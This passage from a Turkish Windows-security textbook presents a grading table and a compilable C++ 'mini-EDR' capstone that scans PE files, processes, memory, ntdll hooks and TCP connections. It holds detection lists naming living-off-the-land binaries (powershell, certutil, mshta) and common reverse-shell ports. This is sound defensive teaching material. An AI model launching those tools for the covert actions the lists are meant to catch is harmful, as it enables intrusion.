| RAII / Modern C++ | 5 | Handle leak yok, exception-safe |
| Service modu | 5 | sc.exe ile kurulum/başlatma |
| Kod kalitesi | 5 | Yorum, yapı, okunabilirlik |
| **TOPLAM** | **100** | |

---

## 📝 Genişletme Önerileri (İsteğe Bağlı)

Projeyi daha ileri taşımak isteyenler için:

1. **YARA kuralları entegrasyonu** — PE Scanner'a YARA pattern matching ekle
2. **ETW Consumer** — Event Tracing for Windows ile kernel event'lerini dinle (CreateProcessNotify olmadan)
3. **Web Dashboard** — Basit HTTP sunucu + HTML dashboard ile alert'leri web'den izle
4. **AMSI entegrasyonu** — Antimalware Scan Interface ile script tarama
5. **Sigma Rules** — Sigma formatında kurallar parse et ve process event'lerine uygula

---

## 31.12 — 🏭 Çalışan İskelet Kod: `mini_edr.cpp`

> [!IMPORTANT]
> Aşağıdaki kod **derlenip çalışır** — tüm modüllerin basitleştirilmiş ama fonksiyonel versiyonlarını tek dosyada içerir. İlk adımınız bunu derleyip çalıştırmak, ardından her modülü ayrı `.cpp` dosyalarına taşıyıp genişletmektir.

```cpp
// mini_edr.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_edr.cpp bcrypt.lib Ws2_32.lib 
//          Advapi32.lib Iphlpapi.lib psapi.lib
// Çalıştırma: mini_edr.exe (Yönetici olarak önerilir)

#include <Windows.h>
#include <TlHelp32.h>
#include <iphlpapi.h>
#include <tcpmib.h>
#include <bcrypt.h>
#include <psapi.h>
#include <iostream>
#include <iomanip>
#include <vector>
#include <string>
#include <map>
#include <set>
#include <chrono>
#include <mutex>
#include <fstream>
#include <cstdint>
#include <algorithm>
#include <sstream>
#include <filesystem>

#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "Ws2_32.lib")
#pragma comment(lib, "Advapi32.lib")
#pragma comment(lib, "Iphlpapi.lib")
#pragma comment(lib, "psapi.lib")

namespace fs = std::filesystem;

// ═══════════════════════════════════════════════════
// RAII Handle (Bölüm 19'dan — tüm modüller kullanır)
// ═══════════════════════════════════════════════════
class WinHandle {
    HANDLE h_;
public:
    explicit WinHandle(HANDLE h = nullptr) : h_(h) {}
    ~WinHandle() { if (h_ && h_ != INVALID_HANDLE_VALUE) CloseHandle(h_); }
    WinHandle(const WinHandle&) = delete;
    WinHandle& operator=(const WinHandle&) = delete;
    HANDLE Get() const { return h_; }
    bool IsValid() const { return h_ && h_ != INVALID_HANDLE_VALUE; }
};

// ═══════════════════════════════════════════════════
// EVENT ENGINE — Merkezi alarm sistemi (Bölüm 18, 19)
// ═══════════════════════════════════════════════════
enum class Severity { INFO, WARNING, CRITICAL };

struct Alert {
    Severity    severity;
    std::string module;
    std::string message;
    std::string timestamp;
};

class EventEngine {
    std::mutex mutex_;
    std::vector<Alert> alerts_;
    
    std::string Now() {
        auto t = std::chrono::system_clock::to_time_t(
            std::chrono::system_clock::now());
        char buf[32];
        std::strftime(buf, sizeof(buf), "%H:%M:%S", std::localtime(&t));
        return buf;
    }
public:
    void Submit(Severity sev, const std::string& mod, const std::string& msg) {
        std::lock_guard<std::mutex> lock(mutex_);
        Alert a{sev, mod, msg, Now()};
        alerts_.push_back(a);
        
        // Konsol çıktısı (renkli)
        HANDLE hCon = GetStdHandle(STD_OUTPUT_HANDLE);
        WORD color = 7; // default
        if (sev == Severity::WARNING)  color = 14; // yellow
        if (sev == Severity::CRITICAL) color = 12; // red
        
        SetConsoleTextAttribute(hCon, 8);
        std::cout << "[" << a.timestamp << "] ";
        SetConsoleTextAttribute(hCon, color);
        std::cout << "[" << mod << "] ";
        SetConsoleTextAttribute(hCon, 7);
        std::cout << msg << std::endl;
    }
    
    int AlertCount() const { return static_cast<int>(alerts_.size()); }
    
    void SaveReport(const std::string& path) {
        std::lock_guard<std::mutex> lock(mutex_);
        std::ofstream f(path);
        f << "=== Mini-EDR Report ===\n";
        for (auto& a : alerts_) {
            f << "[" << a.timestamp << "] [" << a.module << "] " 
              << a.message << "\n";
        }
        f << "\nToplam alert: " << alerts_.size() << "\n";
    }
};

// ═══════════════════════════════════════════════════
// MODÜL 1: PE SCANNER (Bölüm 10, 22)
// ═══════════════════════════════════════════════════
void ScanPEFiles(EventEngine& eng, const std::wstring& dir) {
    int scanned = 0, alerts = 0;
    
    for (auto& entry : fs::directory_iterator(dir)) {
        auto ext = entry.path().extension().string();
        std::transform(ext.begin(), ext.end(), ext.begin(), ::tolower);
        if (ext != ".exe" && ext != ".dll") continue;
        scanned++;
        
        WinHandle hFile(CreateFileW(entry.path().c_str(), GENERIC_READ,
            FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr));
        if (!hFile.IsValid()) continue;
        
        // MZ + PE signature check
        IMAGE_DOS_HEADER dos{};
        DWORD read;
        ReadFile(hFile.Get(), &dos, sizeof(dos), &read, nullptr);
        if (dos.e_magic != IMAGE_DOS_SIGNATURE) continue;
        
        SetFilePointer(hFile.Get(), dos.e_lfanew, nullptr, FILE_BEGIN);
        IMAGE_NT_HEADERS nt{};
        ReadFile(hFile.Get(), &nt, sizeof(nt), &read, nullptr);
        if (nt.Signature != IMAGE_NT_SIGNATURE) continue;
        
        // RWX section kontrolü
        auto* sec = IMAGE_FIRST_SECTION(&nt);
        for (WORD i = 0; i < nt.FileHeader.NumberOfSections; i++) {
            IMAGE_SECTION_HEADER sh{};
            SetFilePointer(hFile.Get(), dos.e_lfanew + sizeof(IMAGE_NT_HEADERS) 
                + i * sizeof(IMAGE_SECTION_HEADER), nullptr, FILE_BEGIN);
            ReadFile(hFile.Get(), &sh, sizeof(sh), &read, nullptr);
            
            if ((sh.Characteristics & IMAGE_SCN_MEM_EXECUTE) &&
                (sh.Characteristics & IMAGE_SCN_MEM_WRITE)) {
                char name[9] = {};
                memcpy(name, sh.Name, 8);
                std::string narrow(entry.path().filename().string());
                eng.Submit(Severity::CRITICAL, "PE", 
                    narrow + " → RWX section: " + name);
                alerts++;
            }
        }
    }
    eng.Submit(Severity::INFO, "PE", 
        std::to_string(scanned) + " dosya tarandı, " + 
        std::to_string(alerts) + " alert");
}

// ═══════════════════════════════════════════════════
// MODÜL 2: PROCESS MONITOR (Bölüm 12)
// ═══════════════════════════════════════════════════
class ProcessMonitor {
    std::set<DWORD> knownPids_;
    
    static const std::vector<std::string>& Lolbins() {
        static std::vector<std::string> bins = {
            "powershell.exe", "cmd.exe", "certutil.exe", 
            "mshta.exe", "wscript.exe", "cscript.exe",
            "regsvr32.exe", "msbuild.exe", "rundll32.exe"
        };
        return bins;
    }
public:
    void Poll(EventEngine& eng) {
        std::set<DWORD> currentPids;
        WinHandle hSnap(CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0));
        if (!hSnap.IsValid()) return;
        
        PROCESSENTRY32 pe{};
        pe.dwSize = sizeof(pe);
        if (Process32First(hSnap.Get(), &pe)) {
            do {
                currentPids.insert(pe.th32ProcessID);
                
                if (knownPids_.find(pe.th32ProcessID) == knownPids_.end() &&
                    !knownPids_.empty()) {
                    // Yeni process tespit edildi
                    std::string name = pe.szExeFile;
                    std::string lower = name;
                    std::transform(lower.begin(), lower.end(), lower.begin(), ::tolower);
                    
                    bool isLolbin = false;
                    for (auto& lb : Lolbins()) {
                        if (lower == lb) { isLolbin = true; break; }
                    }
                    
                    if (isLolbin) {
                        eng.Submit(Severity::WARNING, "Process",
                            "LOLBIN baslatildi: " + name + " (PID=" + 
                            std::to_string(pe.th32ProcessID) + ", PPID=" +
                            std::to_string(pe.th32ParentProcessID) + ")");
                    } else {
                        eng.Submit(Severity::INFO, "Process",
                            "Yeni process: " + name + " (PID=" +
                            std::to_string(pe.th32ProcessID) + ")");
                    }
                }
            } while (Process32Next(hSnap.Get(), &pe));
        }
        knownPids_ = currentPids;
    }
};

// ═══════════════════════════════════════════════════
// MODÜL 3: MEMORY SCANNER (Bölüm 14)
// ═══════════════════════════════════════════════════
void ScanProcessMemory(EventEngine& eng, DWORD pid) {
    WinHandle hProc(OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, 
                                 FALSE, pid));
    if (!hProc.IsValid()) return;
    
    MEMORY_BASIC_INFORMATION mbi{};
    uintptr_t addr = 0;
    int rwxCount = 0;
    
    while (VirtualQueryEx(hProc.Get(), reinterpret_cast<void*>(addr), 
                           &mbi, sizeof(mbi))) {
        if (mbi.State == MEM_COMMIT && mbi.Type == MEM_PRIVATE &&
            (mbi.Protect == PAGE_EXECUTE_READWRITE)) {
            rwxCount++;
            if (rwxCount <= 3) { // İlk 3 tanesini raporla
                std::ostringstream oss;
                oss << "PID=" << pid << " RWX bellek @ 0x" << std::hex 
                    << reinterpret_cast<uintptr_t>(mbi.BaseAddress)
                    << " (" << std::dec << (mbi.RegionSize/1024) << " KB)";
                eng.Submit(Severity::CRITICAL, "Memory", oss.str());
            }
        }
        addr = reinterpret_cast<uintptr_t>(mbi.BaseAddress) + mbi.RegionSize;
        if (addr == 0) break; // overflow guard
    }
}

// ═══════════════════════════════════════════════════
// MODÜL 4: HOOK DETECTOR (Bölüm 11, 13)
// ═══════════════════════════════════════════════════
void DetectNtdllHooks(EventEngine& eng) {
    auto* ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return;
    
    const char* funcs[] = {
        "NtCreateFile", "NtOpenProcess", "NtAllocateVirtualMemory",
        "NtWriteVirtualMemory", "NtCreateThreadEx", "NtProtectVirtualMemory"
    };
    
    int hooked = 0;
    for (auto* name : funcs) {
        auto* addr = reinterpret_cast<uint8_t*>(GetProcAddress(ntdll, name));
        if (!addr) continue;
        
        // Normal x64 syscall stub: 4C 8B D1 B8 XX XX 00 00
        bool clean = (addr[0] == 0x4C && addr[1] == 0x8B && addr[2] == 0xD1);
        if (!clean) {
            hooked++;
            std::ostringstream oss;
            oss << name << " HOOKED! Bytes: ";
            for (int i = 0; i < 6; i++)
                oss << std::hex << std::setfill('0') << std::setw(2) 
                    << (int)addr[i] << " ";
            eng.Submit(Severity::CRITICAL, "Hook", oss.str());
        }
    }
    
    if (hooked == 0)
        eng.Submit(Severity::INFO, "Hook", "ntdll temiz — hook tespit edilmedi ✓");
    else
        eng.Submit(Severity::WARNING, "Hook", 
            std::to_string(hooked) + " fonksiyon hooklanmış!");
}

// ═══════════════════════════════════════════════════
// MODÜL 5: NETWORK LOGGER (Bölüm 17)
// ═══════════════════════════════════════════════════
void CheckNetworkConnections(EventEngine& eng) {
    ULONG size = 0;
    GetExtendedTcpTable(nullptr, &size, FALSE, AF_INET, 
                         TCP_TABLE_OWNER_PID_ALL, 0);
    auto buffer = std::make_unique<uint8_t[]>(size);
    
    if (GetExtendedTcpTable(buffer.get(), &size, FALSE, AF_INET,
                             TCP_TABLE_OWNER_PID_ALL, 0) != NO_ERROR) return;
    
    auto* table = reinterpret_cast<MIB_TCPTABLE_OWNER_PID*>(buffer.get());
    
    // Şüpheli portlar
    std::set<uint16_t> suspiciousPorts = {4444, 5555, 8888, 1337, 31337};
    int suspicious = 0;
    
    for (DWORD i = 0; i < table->dwNumEntries; i++) {
        auto& row = table->table[i];
        if (row.dwState != MIB_TCP_STATE_ESTAB) continue;
        
        uint16_t remotePort = ntohs(static_cast<uint16_t>(row.dwRemotePort));
        
        if (suspiciousPorts.count(remotePort)) {
            IN_ADDR remoteAddr;
            remoteAddr.S_un.S_addr = row.dwRemoteAddr;
            char ip[16];
            inet_ntop(AF_INET, &remoteAddr, ip, sizeof(ip));
            
            eng.Submit(Severity::CRITICAL, "Network",
                "Supheli baglanti: PID=" + std::to_string(row.dwOwningPid) + 
                " → " + ip + ":" + std::to_string(remotePort));
            suspicious++;
        }
    }
    
    eng.Submit(Severity::INFO, "Network", 
        std::to_string(table->dwNumEntries) + " TCP baglanti, " +
        std::to_string(suspicious) + " supheli");
}

// ═══════════════════════════════════════════════════
// ANA PROGRAM — TÜM MODÜLLER BİRLEŞİK
// ═══════════════════════════════════════════════════
int main() {
    SetConsoleOutputCP(CP_UTF8);
    
    std::cout << R"(
  __  __ _       _       _____ ____  ____  
 |  \/  (_)_ __ (_)     | ____|  _ \|  _ \ 
 | |\/| | | '_ \| |_____|  _| | | | | |_) |
 | |  | | | | | | |_____| |___| |_| |  _ < 
 |_|  |_|_|_| |_|_|     |_____|____/|_| \_\
                                            
    )" << std::endl;
    
    std::cout << "=== Mini-EDR v1.0 — Berkehan Arda OZDEMIR ===" << std::endl;
    std::cout << "(Tum kitabi birlestiren capstone proje)\n" << std::endl;
    
    EventEngine events;
    ProcessMonitor procMon;
    
    events.Submit(Severity::INFO, "System", "Mini-EDR baslatildi");
    
    // ── Tek seferlik taramalar ──
    std::cout << "\n━━━ AŞAMA 1: Statik Taramalar ━━━\n" << std::endl;
    
    // 1. ntdll hook tespiti
    DetectNtdllHooks(events);
    
    // 2. PE tarama (System32'den ilk 50 dosya)
    ScanPEFiles(events, L"C:\\Windows\\System32");
    
    // 3. Ağ bağlantıları
    CheckNetworkConnections(events);
    
    // ── Process monitor döngüsü (3 tur) ──
    std::cout << "\n━━━ AŞAMA 2: Aktif Izleme (3 tur × 3 sn) ━━━\n" << std::endl;
    
    for (int round = 1; round <= 3; round++) {
        std::cout << "\n--- Tur " << round << "/3 ---" << std::endl;
        
        // Process polling
        procMon.Poll(events);
        
        // Her turda bellek taraması (kendi process'imiz)
        ScanProcessMemory(events, GetCurrentProcessId());
        
        if (round < 3) {
            std::cout << "  (3 saniye bekleniyor...)" << std::endl;
            Sleep(3000);
        }
    }
    
    // ── Rapor ──
    std::cout << "\n━━━ SONUÇ ━━━\n" << std::endl;
    std::cout << "  Toplam alert: " << events.AlertCount() << std::endl;
    
    events.SaveReport("mini_edr_report.txt");
    std::cout << "  Rapor kaydedildi: mini_edr_report.txt" << std::endl;
    
    std::cout << "\n  ✓ Mini-EDR taramasi tamamlandi." << std::endl;
    std::cout << "  Sonraki adimlar:" << std::endl;
    std::cout << "    1. Her modülü ayrı .cpp dosyasına taşı" << std::endl;
    std::cout << "    2. CryptoEngine ekle (AES-GCM log şifreleme)" << std::endl;
    std::cout << "    3. ServiceWrapper ekle (Windows servisi)" << std::endl;
    std::cout << "    4. Sürekli izleme döngüsü (while true + sleep)" << std::endl;
    
    return 0;
}
```

> [!TIP] **Nereden Başlamalı?**
> 1. Yukarıdaki kodu **olduğu gibi** derleyip çalıştırın — çalışan bir EDR iskeletiniz olacak.
> 2. Her modülü ayrı `.h` / `.cpp` dosyasına taşıyın.
> 3. `ScanPEFiles`'a SHA-256 hash ekleme → Bölüm 22'deki `sha256_hasher.cpp`'den alın.
> 4. `CryptoEngine` ekleme → Bölüm 22'deki `aes_gcm.cpp`'den alın.
> 5. `ServiceWrapper` ekleme → Bölüm 8'deki Windows Service kodundan alın.
> 6. `MemoryScanner`'a shellcode imza taraması ekleme → Bölüm 26'daki `shellcode_analyzer.cpp`'den alın.

---

*Bu projeyi tamamladıysanız, Windows internals ve siber güvenlik mühendisliğinde sağlam bir temel inşa etmişsiniz. Tebrikler.*

